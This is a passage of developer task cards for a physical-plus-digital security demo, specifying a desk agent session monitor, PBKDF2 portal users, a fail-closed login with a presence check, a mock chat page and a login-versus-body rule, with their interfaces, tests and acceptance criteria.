- [ ] `pytest agent/tests/test_module_loader.py -q` → all pass, tests: (1) `dummy` loads, `broken`/`badinit`/missing module are skipped with an ERROR log (use `caplog`) and do not stop the others; (2) with `dummy` registered, within 3 s the fake backend receives >= 2 events of type `usb.inserted` with `host == "DESK-01"`; (3) `boom.tick()` raising does not stop the agent: the dummy module keeps emitting and a ping still arrives; (4) `hello.capabilities` contains `dummy_cmd`; `send_cmd("DESK-01","dummy_cmd")` -> `cmd_result ok true detail "dummy ok"`; (5) a module command named `lock` is ignored with a WARNING and the built-in `lock` still works; (6) a module whose `tick()` sleeps 0.2 s logs the "took ... ms" WARNING; (7) `modules: [usb_monitor]` in the real `agent.yaml` while `usb_monitor.py` does not exist yet -> `build_agent` still returns an agent (ERROR logged, no exception).
- [ ] `pytest` (whole repo) passes.

### How to test without hardware
Pure Python with the fixture package above.

### HUMAN steps (if any)
none

### Out of scope
The USB monitor itself (D3.1). Hot reload of modules.

### Gotchas
- A slow `tick()` is only reported, never killed (threads cannot be killed safely).
- Module names are file names without `.py`; reject names containing `.` or `/` (log + skip) so a yaml typo cannot import arbitrary paths.
- Tell D (comment on the PR) the exact import line they may use: `from modules.base import AgentModule` (optional) and that `MODULE = UsbMonitor` is required.

### If blocked
none (pure Python).

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. (and mention D) 2 lines: "plug-in point per role C C-1.3", "D can now build usb_monitor against it".

---

## C1.3 · Session monitor (`auth.lock` / `auth.unlock`)
**Role:** C (Cyber/endpoint) · **Priority:** must · **Size:** M · **Milestone:** C1 · **Hardware:** partly (HUMAN on DESK-01)
**Depends on:** C1.1, C1.2 (`last_lock_cmd_ts`) · **Blocks:** C1.10, C3.1 (unlock rule input), C2.4
**Covers (old IDs):** C1.3
**Read first:** contract §11.2 (`auth.unlock`, `auth.lock`); role C C1.3

### Goal
Turn "the Windows lock screen is showing" into timeline events, with `by: "bvl"` when our own lock caused it. No admin rights and no event-log auditing needed.

### Files
- Create: `agent/session_monitor.py`, `agent/tests/test_session_monitor.py`
- Modify: `agent/desk_agent.py` (only `build_agent`: add a 0.5 s ticker)
- Do NOT touch: anything else

### Interface (exact)
```python
# agent/session_monitor.py
def logonui_running() -> bool
    # any(p.info["name"] and p.info["name"].lower() == "logonui.exe" for p in psutil.process_iter(["name"])); catches psutil.Error per process; False on non-Windows
class SessionMonitor:
    def __init__(self, user: str, emit, last_lock_cmd_ts, *, probe=logonui_running, clock=time.time, debounce_s: float = 1.0, by_window_s: float = 3.0) -> None
        # last_lock_cmd_ts: a callable returning float | None (the agent passes lambda: agent.last_lock_cmd_ts)
    def tick(self) -> None        # call every 0.5 s
    locked: bool | None           # stable state; None until the first tick
```
Behaviour of `tick()`:
1. `raw = probe()`. First tick: set `locked = raw`, emit nothing, return.
2. If `raw == locked`: reset the candidate (`self._cand = None`); return.
3. Else if the candidate is not `raw`: start it (`self._cand = (raw, now)`); return. If the candidate is `raw` and `now - since >= debounce_s`: commit `locked = raw` and emit.
4. Emit locked -> unlocked: `{"type":"auth.unlock","severity":"info","title":"<host> unlocked by <user>","data":{"user":user}}`.
   Emit unlocked -> locked: `{"type":"auth.lock","severity":"info","title":"<host> locked (by <by>)","data":{"user":user,"by":by}}` where `by = "bvl"` if `last_lock_cmd_ts()` is not None and `0 <= now - last_lock_cmd_ts() <= by_window_s + debounce_s` else `"user"` (the debounce delays the commit by up to 1 s, so the 3 s window is measured from the lock command to the commit minus nothing extra: use `by_window_s + debounce_s` = 4 s total).
`build_agent` adds: `sm = SessionMonitor(cfg["user"], agent.emit, lambda: agent.last_lock_cmd_ts); agent.add_ticker("session", sm.tick, 0.5)`. (`agent.emit` fills `host`; titles use `cfg["host"]` passed as a `host` kwarg: add `host: str` as the first constructor argument: `SessionMonitor(host, user, emit, last_lock_cmd_ts, ...)`.)

### Steps
1. Implement `logonui_running` and `SessionMonitor` exactly as above.
2. Tests with a fake clock (`clock=lambda: t[0]`) and a fake probe (`lambda: state[0]`): (a) first tick emits nothing; (b) probe False->True, ticks at t=0,0.5,1.0,1.5 -> exactly one `auth.lock` emitted at t=1.5 (debounce >= 1.0 s after first seen at 0.5) with `by == "user"`; (c) same with `last_lock_cmd_ts` returning t-1.0 -> `by == "bvl"`; (d) `last_lock_cmd_ts` older than 4 s -> `by == "user"`; (e) locked->unlocked emits one `auth.unlock` with `data == {"user":"ana"}`; (f) a 0.5 s flicker (True for one tick then False) emits nothing; (g) no duplicate emits while the state stays the same; (h) `logonui_running()` returns a bool and does not raise on Linux (returns False).
3. Add to the README table (C1.1) the `auth.lock` / `auth.unlock` events.

### Acceptance criteria (all must pass)
- [ ] `pytest agent/tests/test_session_monitor.py -q` → all pass (tests a-h above).
- [ ] Windows-only test (`skipif`): `logonui_running()` is `False` while the desktop is unlocked (the test runs unlocked by definition).
- [ ] `pytest` (whole repo) passes.
- [ ] HUMAN step below observed.

### How to test without hardware
Fake probe + fake clock (above).

### HUMAN steps (if any)
On DESK-01 with the agent running against the fake backend or the real backend (keep `GET /fake/log` or the dashboard open):
1. Press `Win+L`, wait 3 s, unlock. Expected events (in order): `auth.lock` with `by: "user"`, then `auth.unlock`.
2. Send the `lock` command (C1.2 HUMAN step), unlock. Expected: `auth.lock` with `by: "bvl"`, then `auth.unlock`.
3. Verify the debounce: some Windows builds keep `LogonUI.exe` alive briefly after unlock; if you get an extra `auth.lock`/`auth.unlock` pair within 2 s of an unlock, raise `debounce_s` to 1.5 and note it in the PR.
Check the process name on this Windows version: `Get-Process LogonUI -ErrorAction SilentlyContinue | Select Name,Id` while the lock screen is showing (from a second logged-in session or by `Start-Sleep 5; rundll32 user32.dll,LockWorkStation` and checking afterwards via the agent log).

### Out of scope
Windows Security log (C1.10). The Login-vs-Body rule using `auth.unlock` (C3.1).

### Gotchas
- `psutil.process_iter(["name"])` can raise `AccessDenied` per process; the library handles it with `info["name"] = None`: tolerate `None`.
- Tick cost: keep under 100 ms (process list on Windows is ~20-50 ms).

### If blocked
If `LogonUI.exe` is not reliable on the demo laptop, ask C1.10 (Windows Security 4800/4801) to be promoted; otherwise report it to the team before relying on `auth.unlock` in scenario 1.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "LogonUI-based session monitor + debounce", "paste HUMAN step 1-2 results".

---

## C3.4 · Rule helpers: `c_common.py` + `fakes_c.py`
**Role:** C (Cyber/endpoint) · **Priority:** must · **Size:** S · **Milestone:** C2 · **Hardware:** no
**Depends on:** B0.1 · **Blocks:** C3.1, C3.2, C3.3
**Covers (old IDs):** C3.4 (new ID: shared plumbing for the three C rules and their `backend/tests/test_rules_c.py`)
**Read first:** contract §13 (rule API), §14 (`st.body_in`), §15 (`hosts.yaml`); R5

### Goal
Shared code for C's three rules (host/user to zone lookup, "is presence available", `Rule`/`Decision` import with a fallback) and fake `RoomState`/`RuleContext` objects so rules can be tested before B's engine exists.

### Files
- Create: `backend/bvl/rules/c_common.py`, `backend/tests/fakes_c.py`, `backend/tests/test_c_common.py`
- Modify: none
- Do NOT touch: `backend/bvl/rules/__init__.py` (registration happens in each rule card), D's `fakes_d.py`

### Interface (exact)
```python
# backend/bvl/rules/c_common.py
try:
    from bvl.core.engine import Rule, Decision          # B1.5; assumed location and names
except ImportError:                                      # TODO remove when B1.5 is merged
    from dataclasses import dataclass
    class Rule:
        name = "base"; subscribes = ()
        def on_event(self, ev, st, ctx): pass
        def on_tick(self, now, st, ctx): pass
        def on_auth_check(self, req, st, ctx): return None
    @dataclass(frozen=True)
    class Decision:
        decision: str            # "allow" | "deny"
        reason: str = ""

REPO_ROOT = Path(__file__).resolve().parents[3]          # backend/bvl/rules/c_common.py -> repo root
UNAVAILABLE_SENSING = ("uncalibrated", "blinded")

class Bindings:
    def __init__(self, hosts_path: Path | None = None, users_path: Path | None = None) -> None
        # defaults REPO_ROOT/"config"/"hosts.yaml" and REPO_ROOT/"config"/"portal_users.yaml"; a missing/empty file means "no bindings" (never raises)
    def for_user(self, user: str) -> tuple[str | None, str | None]
        # (host, zone). First: portal_users.yaml -> users[user].host / .zone. Else: the hosts.yaml entry whose `users` list contains user -> (host_name, entry["zone"]). Else (None, None)
    def zone_for_host(self, host: str) -> str | None      # hosts.yaml hosts[host].get("zone")
    def display_name(self, user: str) -> str              # portal_users.yaml display_name, else user.capitalize()
    def reload(self) -> None                              # re-read both files (files are read lazily on first use)

def sensing_state(st) -> str | None      # getattr(st, "sensing", None); if None and hasattr(st, "snapshot"): st.snapshot().get("sensing")
def presence_available(st) -> bool       # sensing_state(st) not in UNAVAILABLE_SENSING
def pretty_bytes(n: int) -> str          # "52.4 MB" (decimal: n / 1_000_000, one decimal); < 1_000_000 -> "<x.x> KB" (n/1000)
```
```python
# backend/tests/fakes_c.py   (no pytest import inside; used by test_rules_c.py)
T0 = 1000.0
class FakeState:
    def __init__(self, occupied=(), sensing="ok", extras=None): ...   # occupied: iterable of zone ids with a body
    occupied: set[str]; sensing: str; extras: dict
    def body_in(self, zone) -> bool; def zone_empty(self, zone) -> bool
    def snapshot(self) -> dict            # {"sensing": self.sensing}
class FakeCtx:
    def __init__(self, cfg: dict | None = None)      # cfg = {"login_vs_body": {...}, "exfil": {...}, "bruteforce": {...}}
    t: float                                          # starts at T0
    events: list[dict]                                # every event fed/emitted/alerted, in order; each has id "e_<12-digit counter>", ts, type, host, zone, data
    alerts: list[dict]; emitted: list[dict]
    commands: list[tuple]                             # (host, cmd, args) exactly as passed to command(); args is None if not given
    def now(self) -> float
    def config(self, name) -> dict                    # copy of cfg.get(name, {})
    def cooldown(self, key, seconds) -> bool          # True (and record t) if not in cooldown at self.t, else False
    def emit(self, type, *, severity="info", title="", layer=None, zone=None, host=None, data=None, related=()) -> dict
    def alert(self, type, *, severity, title, explanation, response, csf, zone=None, host=None, data=None, related=()) -> dict
        # merges explanation/response/csf into data; asserts severity in (medium, high, critical); asserts len(title) <= 80; calls bvl.csf.check(csf) if bvl.csf is importable
    def command(self, host, cmd, args=None, reason="") -> str    # records (host, cmd, args), returns "c_<n>"
    def recent(self, type_prefix, within_s, **match) -> list[dict]   # ts >= t-within_s, type startswith, data__field=value filters
    def feed(self, rule, st, type, *, at=None, host=None, zone=None, data=None) -> dict
        # at not None: self.t = T0 + at; builds the event, appends to events, calls rule.on_event(ev, st, self); returns ev
    def auth_check(self, rule, st, req, *, at=None)   # at not None: self.t = T0 + at; returns rule.on_auth_check(req, st, self)
    def tick(self, rule, st, at) -> None              # self.t = T0 + at; rule.on_tick(self.t, st, self)
```

### Steps
1. Write `c_common.py` (YAML via `yaml.safe_load`; tolerate `None`).
2. Write `fakes_c.py` exactly as specified.
3. `test_c_common.py`: with `tmp_path` yaml files: `for_user("ana")` -> `("DESK-01","desk")` from portal_users; user only in hosts.yaml `users: [carol]` -> that host/zone; unknown -> `(None, None)`; missing files -> `(None, None)` and `zone_for_host("X") is None`; `display_name("ana") == "Ana"` from yaml, `display_name("zed") == "Zed"`; `presence_available(FakeState(sensing="blinded")) is False`, `"ok"` True, `"replay"` True; `pretty_bytes(52_428_800) == "52.4 MB"`, `pretty_bytes(500) == "0.5 KB"`; FakeCtx self-tests: `cooldown("k",10)` True then False then True after `ctx.t += 11`; `alert(..., csf=[...])` merges into `data`; `command` records `(host, cmd, None)`.

### Acceptance criteria (all must pass)
- [ ] `pytest backend/tests/test_c_common.py -q` → all pass.
- [ ] `python -c "import sys; sys.path.insert(0,'backend'); import bvl.rules.c_common"` exits 0 (with and without B's engine merged).
- [ ] `pytest` (whole repo) passes.

### How to test without hardware
Pure Python.

### HUMAN steps (if any)
none

### Out of scope
The rules themselves (C3.1-C3.3). `backend/bvl/rules/__init__.py`.

### Gotchas
- `Decision` is constructed as `Decision("deny", "reason")` (contract §13.3): keep the positional order (decision, reason). If B1.5 names the attribute differently, adapt `c_common.py` only and tell B in the PR.
- `st.sensing` is an assumption about B's `RoomState` (contract §14 has a `sensing` field); `sensing_state` falls back to `snapshot()`.

### If blocked
If B's engine already exists, delete the fallback block only after `from bvl.core.engine import Rule, Decision` works.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "shared rule helpers + fakes", "check Decision/Rule import vs B1.5".

---

## C2.1 · Portal users: PBKDF2 hashes, `portal_users.yaml`, `hashpw.py`
**Role:** C (Cyber/endpoint) · **Priority:** must · **Size:** M · **Milestone:** C2 · **Hardware:** no
**Depends on:** B0.1 · **Blocks:** C2.2, C3.1 (reads `portal_users.yaml`)
**Covers (old IDs):** C2.1
**Read first:** contract §15, §17; role C C-2

### Goal
Users and their password hashes live in `config/portal_users.yaml` (never plaintext); a helper creates entries; `ana` is bound to host DESK-01 / zone desk.

### Files
- Create: `portal/users.py`, `portal/hashpw.py`, `config/portal_users.yaml`, `portal/tests/test_users.py`
- Modify: none
- Do NOT touch: `portal/portal.py` (C2.2)

### Interface (exact)
`config/portal_users.yaml` schema (every field required):
```yaml
users:
  ana:
    display_name: "Ana"
    host: DESK-01          # null for users without a bound desk
    zone: desk             # null for users without a bound desk
    password_hash: "pbkdf2_sha256$200000$<32 hex salt>$<64 hex hash>"
  bogdan:
    display_name: "Bogdan"
    host: null
    zone: null
    password_hash: "pbkdf2_sha256$200000$<...>$<...>"
```
Hash format: `pbkdf2_sha256$<iterations>$<salt_hex>$<hash_hex>`; salt = `secrets.token_bytes(16)` (32 hex chars); hash = `hashlib.pbkdf2_hmac("sha256", password.encode("utf-8"), salt, iterations).hex()` (64 hex chars); iterations = **200000**.
```python
# portal/users.py
ITERATIONS = 200_000
def hash_password(password: str, salt: bytes | None = None, iterations: int = ITERATIONS) -> str
def verify_password(password: str, stored: str) -> bool        # parses stored; hmac.compare_digest on the hex digests; False (never raises) on malformed input
def load_users(path: str | Path) -> dict[str, dict]            # users mapping from yaml; raises ValueError if a user lacks password_hash
def authenticate(users: dict, username: str, password: str) -> bool
    # ALWAYS runs one PBKDF2 even for unknown users (verify against a module-level dummy hash) so timing does not reveal valid usernames; username compared case-insensitively (lowercased)
```
CLI (prints a YAML snippet, never writes files):
```
py portal\hashpw.py --user ana [--display-name Ana] [--host DESK-01] [--zone desk] [--password <pw>]
```
Without `--password` it prompts with `getpass.getpass("Password: ")` (twice, must match). Output (to stdout) exactly:
```
  ana:
    display_name: "Ana"
    host: DESK-01
    zone: desk
    password_hash: "pbkdf2_sha256$200000$<salt>$<hash>"
```
(`host`/`zone` print `null` when the flags are omitted; indentation is 2 spaces so the snippet can be pasted under `users:`.)
**Demo passwords (fake, public, for scenario 3 and tests):** `ana` = `CorpAI-Demo-Ana-1`, `bogdan` = `CorpAI-Demo-Bogdan-1`. Generate the two hashes with `hashpw.py` and paste them into the yaml. The team may change them later (regenerate hashes; tell the attacker-laptop operator).

### Steps
1. Write `users.py` and `hashpw.py`.
2. Generate the two hashes with the CLI (`py portal\hashpw.py --user ana --display-name Ana --host DESK-01 --zone desk --password CorpAI-Demo-Ana-1`) and write `config/portal_users.yaml`.
3. Tests: round trip `verify_password("x", hash_password("x"))` True, wrong password False; two hashes of the same password differ (random salt); `hash_password` of `"x"` with a fixed 16-byte salt equals the value computed by `hashlib.pbkdf2_hmac` directly; malformed stored strings (`""`, `"plain"`, `"pbkdf2_sha256$x$y$z"`) -> False; `load_users` on the real `config/portal_users.yaml`: keys `ana`, `bogdan`; `ana.host == "DESK-01"`, `ana.zone == "desk"`; `authenticate(users,"ana","CorpAI-Demo-Ana-1")` True, wrong password False, `authenticate(users,"nobody","x")` False; username `"ANA"` works; the yaml contains no key `password`; CLI run via `subprocess.run([sys.executable, "portal/hashpw.py", "--user", "t", "--password", "pw"])` prints a line starting `  t:` and a hash matching `^pbkdf2_sha256\$200000\$[0-9a-f]{32}\$[0-9a-f]{64}$`.

### Acceptance criteria (all must pass)
- [ ] `pytest portal/tests/test_users.py -q` → all pass.
- [ ] `pytest tools/tests/test_no_secrets.py -q` (from C6.2, if merged) still passes (test 5 now runs on the real yaml).
- [ ] `pytest` (whole repo) passes.

### How to test without hardware
Pure Python.

### HUMAN steps (if any)
none

### Out of scope
The web app (C2.2). Password change / user management UI.

### Gotchas
- 200 000 PBKDF2 iterations take ~50-150 ms: fine for login, but keep test counts low.
- Never log or echo a password. The `--password` flag is for demo/test convenience only.
- The hashes are public (repo is public): fine, passwords are fake demo values.

### If blocked
none.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "PBKDF2 users + hashpw CLI", "check yaml has hashes only".

---

## C2.2 · Portal login flow + presence check (fail closed)
**Role:** C (Cyber/endpoint) · **Priority:** must · **Size:** L · **Milestone:** C2 · **Hardware:** no
**Depends on:** C2.1; C1.9 (fake backend, for the manual run) · **Blocks:** C2.3, C2.6, C4.2, C2.4
**Covers (old IDs):** C2.2
**Read first:** contract §11.2 (`auth.attempt`), §12.1 (`/api/events`, `/api/auth/check`), §17; role C C-2

### Goal
The CorpAI portal on port 8100: password check, then ask the backend "is a body at the desk?", and only then create a session. Backend unreachable or erroring = deny (fail closed).

### Files
- Create: `portal/portal.py`, `portal/backend_client.py`, `portal/templates/base.html`, `portal/templates/login.html`, `portal/templates/blocked.html`, `portal/static/style.css`, `portal/tests/conftest.py`, `portal/tests/test_portal_login.py`
- Modify: `backend/requirements.txt` (add pinned `jinja2`, `python-multipart`; `fastapi`, `httpx` exist)
- Do NOT touch: `portal/users.py` (C2.1); chat route/template is C2.3

### Interface (exact)
Routes:
| Method + path | Behaviour |
|---|---|
| `GET /` | 303 -> `/chat` if a valid session cookie, else 303 -> `/login` |
| `GET /login` | 200, renders `login.html` (form with `username`, `password`, submit) |
| `POST /login` | form fields `username`, `password` (`application/x-www-form-urlencoded`). Flow below |
| `GET /healthz` | 200 `{"ok": true}` (used by preflight/B5) |
| `GET /chat`, `POST /chat/ask`, `POST /logout` | C2.3 (this card only provides the session helper they use) |
`POST /login` flow (source IP = `request.client.host`):
1. `ok = users.authenticate(users, username, password)`.
2. Emit to the backend `POST /api/events` (body = event without id/ts): `{"type":"auth.attempt","layer":"digital","severity":"info" if ok else "low","source":"portal","title":"Portal login attempt for <username> (<ok|wrong password>)","data":{"user":<username lowercased>,"source_ip":<ip>,"kind":"web","password_ok":<bool>}}`. If this POST fails, log WARNING and continue (never block the login flow on logging).
3. If `not ok`: respond **401**, header `X-CorpAI-Decision: bad_password`, page `login.html` with message "Invalid username or password."
4. If ok: `POST {backend}/api/auth/check` with `{"user":<username lowercased>,"source_ip":<ip>,"kind":"web","host_hint":<users[user].host>}` (omit `host_hint` if null). Timeout 2.0 s.
5. Decision `"allow"` (and HTTP 200, valid JSON): create session, respond **303** to `/chat`, header `X-CorpAI-Decision: allow`, cookie set (below).
6. Anything else (decision `"deny"`, HTTP status != 200, timeout, connection error, invalid JSON, missing/unknown `decision`): respond **403**, header `X-CorpAI-Decision: deny`, render `blocked.html` containing exactly: **"Access blocked: physical presence at your workstation could not be verified. Security has been notified."** No cookie.
Cookie: name `corpai_session`, value `secrets.token_urlsafe(32)` (32 random bytes), `HttpOnly`, `SameSite=Strict`, `Path=/`, `Max-Age=3600`, no `Secure` flag (plain HTTP on the demo LAN; honest limit in C6.3). Server-side store only: `SessionStore` (in memory dict `sid -> {"user", "created", "expires"}`), the cookie holds only the random id.
```python
# portal/backend_client.py
class BackendClient:
    def __init__(self, base_url: str, token: str, timeout: float = 2.0) -> None
    async def post_event(self, event: dict) -> None            # POST {base}/api/events, Authorization: Bearer <token>; raises on failure
    async def auth_check(self, req: dict) -> dict              # POST {base}/api/auth/check; returns the JSON dict; raises on any failure
# portal/portal.py
class SessionStore:
    def __init__(self, ttl_s: int = 3600, clock=time.time) -> None
    def create(self, user: str) -> str; def get(self, sid: str | None) -> dict | None; def delete(self, sid: str) -> None
def create_app(users_path: str | Path | None = None, backend=None, clock=time.time) -> FastAPI
    # users_path default config/portal_users.yaml; backend default BackendClient(os.environ.get("BVL_BACKEND_URL","http://127.0.0.1:8000"), os.environ["BVL_TOKEN"])
    # app.state.backend, app.state.sessions, app.state.users are attributes tests may replace
app = create_app()                    # for uvicorn; guarded: if BVL_TOKEN is missing, create_app raises RuntimeError("BVL_TOKEN missing (set it in .env)")
def current_user(request) -> str | None    # helper used by C2.3: reads the cookie, looks up the session
```
Run command: `.venv\Scripts\python.exe -m uvicorn portal:app --app-dir portal --host 0.0.0.0 --port 8100` (load `.env` from repo root at import: a small `load_env()` identical in behaviour to the one in `desk_agent.py`).
Design: simple generic brand "CorpAI Assistant"; do not imitate any real product; `style.css` is plain CSS, no CDN links.

### Steps
1. Write `backend_client.py` with `httpx.AsyncClient`.
2. Write `portal.py` and the three templates (`base.html` with `{% block content %}`; `login.html` extends it and shows an optional `message`; `blocked.html` shows the exact sentence above).
3. `portal/tests/conftest.py`: `sys.path.insert` of `portal/` plus a `FakeBackendClient` fixture class with `events: list`, `checks: list`, `decision: "allow"|"deny"`, `fail: bool` (raise `RuntimeError` in `auth_check` when True), `post_event_fails: bool`.
4. Tests (`fastapi.testclient.TestClient(app, follow_redirects=False)`; build the app with `create_app(users_path=<real yaml>, backend=FakeBackendClient())`; set `BVL_TOKEN=x` via `monkeypatch.setenv` when needed): (1) `GET /login` 200 and contains `name="username"`; (2) right password + decision allow -> 303, `Location: /chat`, `Set-Cookie` contains `corpai_session=`, `HttpOnly`, `SameSite=Strict` (case-insensitive), header `X-CorpAI-Decision: allow`; cookie value length >= 43; (3) right password + deny -> 403, the blocked sentence in the body, no `Set-Cookie`, header `deny`; (4) right password + backend raises -> 403 (fail closed) same page; (5) backend returns `{"decision":"banana"}` -> 403; (6) wrong password -> 401, header `bad_password`, and `auth_check` was NOT called; (7) the event posted for a wrong password has `data.password_ok == False`, `kind == "web"`, `source_ip == "testclient"` (TestClient host) ; for a right password `password_ok == True`; (8) `auth.attempt` posting failure (`post_event_fails=True`) does not change the decision; (9) `auth_check` request body equals `{"user":"ana","source_ip":"testclient","kind":"web","host_hint":"DESK-01"}`; bogdan's body has no `host_hint`; (10) `GET /healthz` -> `{"ok": true}`; (11) `GET /` without cookie -> 303 `/login`; (12) `SessionStore`: `get` returns None after the clock passes the ttl.
5. Manual: start `py agent\tests\fake_backend.py --port 8000 --token test-token --decision deny`, then `$env:BVL_TOKEN="test-token"; .venv\Scripts\python.exe -m uvicorn portal:app --app-dir portal --port 8100`, open `http://127.0.0.1:8100/login`, log in as `ana` / `CorpAI-Demo-Ana-1`: blocked page; in the fake backend terminal type `a` + Enter, log in again: lands on `/chat` (404 until C2.3 is merged: that is fine, the 303 is the check).

### Acceptance criteria (all must pass)
- [ ] `pytest portal/tests/test_portal_login.py -q` → all pass (tests 1-12).
- [ ] `python -c "import sys; sys.path.insert(0,'portal'); import os; os.environ['BVL_TOKEN']='x'; import portal"` exits 0 on Linux.
- [ ] `pytest` (whole repo) passes.

### How to test without hardware
`FakeBackendClient` in pytest; `agent/tests/fake_backend.py` for the manual run.

### HUMAN steps (if any)
none

### Out of scope
Chat page and logout (C2.3), lockout (C2.6), the backend rule (C3.1). The portal emits only `auth.attempt`; the backend engine emits `auth.login` and `response.deny_login` itself (B1.5).

### Gotchas
- Do not call `/api/auth/check` for a wrong password.
- Fail closed means every non-allow outcome is a 403 page, including JSON errors.
- Never put the password or the BVL_TOKEN in logs or events.
- `python-multipart` is required by FastAPI for `Form(...)`.
- 2.0 s timeout covers B's 300 ms engine timeout with margin; do not lower it below 1 s.

### If blocked
No backend: use `agent/tests/fake_backend.py` (C1.9). No `fastapi` templates dir problem: use `Jinja2Templates(directory=str(Path(__file__).parent / "templates"))`.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "login + presence check, fail closed", "check test 4 (backend down = deny)".

---

## C2.3 · Portal chat page (mock answers) + logout
**Role:** C (Cyber/endpoint) · **Priority:** must · **Size:** S · **Milestone:** C2 · **Hardware:** no
**Depends on:** C2.2 · **Blocks:** C2.4
**Covers (old IDs):** C2.3
**Read first:** role C C-2 (C2.3)

### Goal
After login the user sees a chat UI with canned answers, clearly marked as a mock (no LLM is called).

### Files
- Create: `portal/templates/chat.html`, `portal/tests/test_portal_chat.py`
- Modify: `portal/portal.py` (add routes + `canned_answer`), `portal/static/style.css`
- Do NOT touch: login flow code paths from C2.2

### Interface (exact)
| Method + path | Behaviour |
|---|---|
| `GET /chat` | No/invalid session -> 303 `/login`. Else 200 `chat.html`: header "CorpAI Assistant", banner **"Demo assistant: answers are canned, no real AI model is used."**, "Signed in as <display_name>", a message list, a text input, a "Logout" form (`POST /logout`) |
| `POST /chat/ask` | Session required (else 401 JSON `{"error":"not signed in"}`). Form field `message`. Returns JSON `{"reply": "<text>"}` |
| `POST /logout` | Deletes the session, response 303 `/login` with the cookie cleared (`Set-Cookie: corpai_session=; Max-Age=0; Path=/`) |
```python
def canned_answer(message: str) -> str   # case-insensitive keyword rules, first match wins:
```
| If the lower-cased message contains | Reply (exact text) |
|---|---|
| `summar` and `q3` | `[MOCK] Q3 summary: revenue +4%, three incidents closed, one open risk (vendor access review). This is a canned demo answer.` |
| `who am i` | `[MOCK] You are signed in as <display_name>. This is a canned demo answer.` |
| `incident` | `[MOCK] Open incidents: 1 (vendor access review). This is a canned demo answer.` |
| `help` | `[MOCK] Try: "summarise Q3 report", "who am I", "list open incidents".` |
| anything else | `[MOCK] I am a demo assistant with canned answers. Try: "summarise Q3 report".` |
(`canned_answer(message, display_name)` takes the display name as a second argument.) `chat.html` sends the question with `fetch("/chat/ask", {method:"POST", body: new URLSearchParams({message})})` and appends the reply; plain inline JS, no CDN. Escape output (`textContent`, never `innerHTML`).

### Steps
1. Add the routes + template; reuse `current_user`.
2. Tests (TestClient + `FakeBackendClient` from C2.2 conftest; log in first with decision allow and keep the cookie jar): `GET /chat` without cookie -> 303 `/login`; after login 200 and body contains "Demo assistant: answers are canned" and "Signed in as Ana"; `POST /chat/ask` with "Summarise the Q3 report" -> reply equals the table text; "who am i" contains "Ana"; unknown text -> default reply; without cookie -> 401; logout -> 303 `/login`, then `GET /chat` -> 303 `/login` (session gone) and the old cookie value no longer works.

### Acceptance criteria (all must pass)
- [ ] `pytest portal/tests/test_portal_chat.py -q` → all pass.
- [ ] `pytest` (whole repo) passes.

### How to test without hardware
TestClient; manual run as in C2.2 step 5 (type `a` in the fake backend, log in, ask "summarise Q3 report").

### HUMAN steps (if any)
none

### Out of scope
Any real LLM call. Persisting chat history.

### Gotchas
- Do not render user input as HTML (XSS): use `textContent`.
- The page must say it is a mock (judges must not think we call a model).

### If blocked
none.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "chat mock + logout", "check XSS-safe rendering".

---

## C3.1 · `LoginVsBodyRule`
**Role:** C (Cyber/endpoint) · **Priority:** must · **Size:** L · **Milestone:** C2 · **Hardware:** no
**Depends on:** C3.4 (helpers/fakes), C2.1 (`portal_users.yaml`), B1.5 (engine; fallback in `c_common.py`) · **Blocks:** C2.4, scenarios 1 and 3
**Covers (old IDs):** C3.1 (incl. R6 `auth.verified`, edge cases)
**Read first:** contract §11.1 (body_check), §11.2, §13, §24.2; role C C3.1; R6

### Goal
Deny a portal login when nobody is physically at the user's desk (and lock the desk), and lock a desk that gets unlocked while empty. Allow and say so ("login verified by physical presence") when a body is there.

### Files
- Create: `backend/bvl/rules/login_vs_body.py`, `backend/tests/test_rules_c.py` (this card creates the file with the `LoginVsBodyRule` section; C3.2/C3.3 append their own sections)
- Modify: `backend/bvl/rules/__init__.py` (add **only** the one line `("login_vs_body", "LoginVsBodyRule"),` to the rule table, contract §13.1; nothing else in the file; B resolves conflicts), `config/rules.yaml` (only the `login_vs_body:` block, see below)
- Do NOT touch: other rules' files

### Interface (exact)
```python
class LoginVsBodyRule(Rule):
    name = "login_vs_body"
    subscribes = ("auth.unlock",)
    def __init__(self, bindings: Bindings | None = None) -> None      # default Bindings()
    def on_auth_check(self, req, st, ctx) -> Decision | None
    def on_event(self, ev, st, ctx) -> None
    def on_tick(self, now, st, ctx) -> None
```
Config block (`config/rules.yaml`, key `login_vs_body`; defaults in code): `{lock_on_deny: true, unlock_grace_s: 2.0, cooldown_s: 30}`. These are exactly the contract §15 keys; make the yaml block match.
`req` = `{user, source_ip, kind, host_hint?}` (contract §12.1).

`on_auth_check(req, st, ctx)`:
1. `host, zone = bindings.for_user(user)`; if `host is None`: `host = req.get("host_hint")`; if `zone is None and host`: `zone = bindings.zone_for_host(host)`. If still no `zone` -> return `None` (user is not bound to a desk: no objection, no event). (Decision: unbound users, e.g. `bogdan`, are not gated.)
2. If `not presence_available(st)` (sensing `uncalibrated` or `blinded`): `ctx.alert("alert.login_no_body", severity="medium", title="Login allowed: presence unavailable (<sensing>)", explanation="<Name>'s password was accepted from <ip> but the room sensing is <sensing>, so presence at <host> could not be checked. Login allowed with a warning.", response="alert only", csf=["PR.AA-03","DE.CM-03","DE.AE-03"], zone=zone, host=host, data={"user":user,"source_ip":ip,"degraded":True,"sensing":sensing})`; return `None`. (Policy choice: availability over security when the sensor is down; say it in the pitch if asked. Cooldown: `ctx.cooldown(f"login_degraded:{user}", cooldown_s)`.)
